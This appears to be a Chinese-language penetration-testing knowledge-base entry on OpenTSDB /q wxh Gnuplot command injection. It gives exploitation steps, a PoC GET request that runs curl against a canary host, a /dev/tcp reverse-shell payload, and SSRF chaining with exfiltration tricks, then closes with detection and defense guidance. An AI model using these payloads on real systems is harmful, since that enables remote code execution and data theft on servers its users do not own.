---
id: web-java-component-opentsdb-q-wxh-gnuplot-command-injection
title: OpenTSDB /q 的 wxh 参数注入 Gnuplot 命令行：反引号执行任意命令
type: scenario
domain: web
path: web/java/component
technique: opentsdb-q-wxh-gnuplot-command-injection
tags:
- opentsdb
- gnuplot
- command-injection
- rce
- ssrf
- wxh
- internal-service
- canary
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V952
  verified_at: '2026-11-18T04:46:39+08:00'
  notes: 已对照原文核对 /q 的 wxh 反引号 payload 一致；verifier 修正了原理表述（Gnuplot 命令替换而非 Runtime.exec shell 拼接，删除 --size）。原文仅给 payload 与外链，未给版本区间；未执行 PoC，机制为通用 Gnuplot 反引号替换解释。
url: /docs/web/java/component/web-java-component-opentsdb-q-wxh-gnuplot-command-injection/
draft: false
kb_aliases:
- OpenTSDB RCE
- OpenTSDB gnuplot 注入
- wxh 命令注入
- /q 反引号命令执行
- OpenTSDB SSRF canary
---

## 一句话结论

OpenTSDB 的 `/q` 图形接口把 `wxh`（宽 x 高）参数拼进 Gnuplot 绘图命令，而 Gnuplot 在解析命令时会执行反引号内的命令替换，因此 `wxh=1900x770`curl CANARY`` 可在 OpenTSDB 服务器上执行任意命令；响应是 PNG 图片不回显命令输出，属于盲 RCE，常被用作盲 SSRF 打内网 OpenTSDB 的一步到位链。

## 原理

- `/q` 是 OpenTSDB 的图形查询端点：接收指标、时间范围、样式等参数，调用 Gnuplot 生成 PNG 图表并返回。
- 其中 `wxh` 参数作为图表尺寸进入 OpenTSDB 生成的 Gnuplot 绘图命令（如 `set terminal png size WxH` 一类），该值未做严格数字校验。Gnuplot 解析命令时支持反引号命令替换（内部经 popen 调用 shell）：在 `wxh=1900x770`curl CANARY`` 中，`curl CANARY` 先被执行，其输出替换进参数后 Gnuplot 继续绘图。
- Gnuplot 同时也支持 `system()` 等能力；即使参数位置改变，只要用户可控值进入 Gnuplot 命令且反引号未被转义/过滤，命令注入就成立。
- 因为 HTTP 响应是图片，命令输出不直接回显给攻击者；攻击者用 `curl`/`wget`/DNS 查询把结果外带，或直接反弹 shell。这也是它适合作为 blind SSRF 链的原因：入口 SSRF 只负责把带反引号的 URL 送进内网 OpenTSDB，回连由 OpenTSDB 发出。
- 为什么成立：`wxh` 是用户可控字符串，未经严格数字格式校验就进入 Gnuplot 命令；Gnuplot 的命令替换语义把数据当代码执行。

## 触发条件

- OpenTSDB 的 `/q` 端点可访问（默认 4242，常见也经 80/8080 反代）。
- 目标版本用 Gnuplot 生成图片且 `wxh` 未做严格校验（老版本默认行为）。
- 目标能出网到攻击者 canary，或攻击者能通过其他副作用观察命令执行。
- 在盲 SSRF 场景中，入口 SSRF 需能向 `host:4242` 发送带特殊字符的 URL（注意 URL 编码）。

## 利用步骤

1. 确认 `/q` 可访问且返回 PNG：提交一个正常查询（带 `wxh=1900x770`），看 Content-Type 是否为 `image/png`。
2. 在 canary 上启动 HTTP/DNS 监听，构造 `wxh=1900x770%60curl%20CANARY%60`（反引号 URL 编码为 `%60`）。
3. 提交查询，观察 canary 是否收到 OpenTSDB 服务器发出的请求；收到即确认命令执行。
4. 需要交互 shell 时，把反引号内命令换成反弹 shell（注意 Gnuplot 进程环境、命令长度和 URL 编码）。
5. 在盲 SSRF 场景中，把该完整 URL 作为入口 SSRF 的目标，由内网 OpenTSDB 发起命令与回连；命令输出可通过 `curl "$(command)"` 形式外带到 canary。

## PoC

```text
GET /q?start=2016/04/13-10:21:00&ignore=2&m=sum:jmxdata.cpu&o=&yrange=[0:]&key=out%20right%20top&wxh=1900x770%60curl%20CANARY%60&style=linespoint&png
```

URL 解码后 `wxh` 为：

```text
1900x770`curl CANARY`
```

反弹 shell 形态（示意，需按目标 shell 调整）：

```text
wxh=1900x770%60bash%20-c%20%22bash%20-i%20%3E%26%20/dev/tcp/CANARY/4444%200%3E%261%22%60
```

## 变体与关联

- 变体：若 `wxh` 被过滤为纯数字，检查其他传给 Gnuplot 的参数（`yrange`、`key`、`style` 等）是否同样进入命令行；不同版本过滤策略不同。
- 变体：把命令输出编码进 DNS 查询或写入 Web 目录再读取，绕开 PNG 无回显的限制。
- 关联：[[web-generic-ssrf-internal-service-canary-endpoint-catalog]]——OpenTSDB 在 canary 端点库中的位置；[[web-generic-ssrf-blind-canary-sidechannel-internal-host-discovery]]——盲 SSRF 的验证与侧信道。
- 关联：[[web-generic-command-injection-include-param-quote-newline-urlencoding]]——参数进入 shell 命令行导致命令注入的通用案例。
- 边界：`/q` 关闭、Gnuplot 禁用反引号命令替换、参数白名单严格、出站被阻断时失效；新版 OpenTSDB 可能已修复。

## 检测与防御

- 检测：`/q` 请求的 `wxh` 等参数包含反引号、`$()`、分号、管道等 shell 元字符；OpenTSDB 进程派生出 `curl`/`bash`/`sh` 等异常子进程；出站请求来自 OpenTSDB 主机而非 Web 层。
- 防御：升级 OpenTSDB；对 `wxh` 做严格的 `^\d+x\d+$` 校验；用参数数组而非 shell 字符串调用 Gnuplot；限制 Gnuplot 可用命令与 OpenTSDB 出站网络；不需要图形功能时关闭 `/q`。
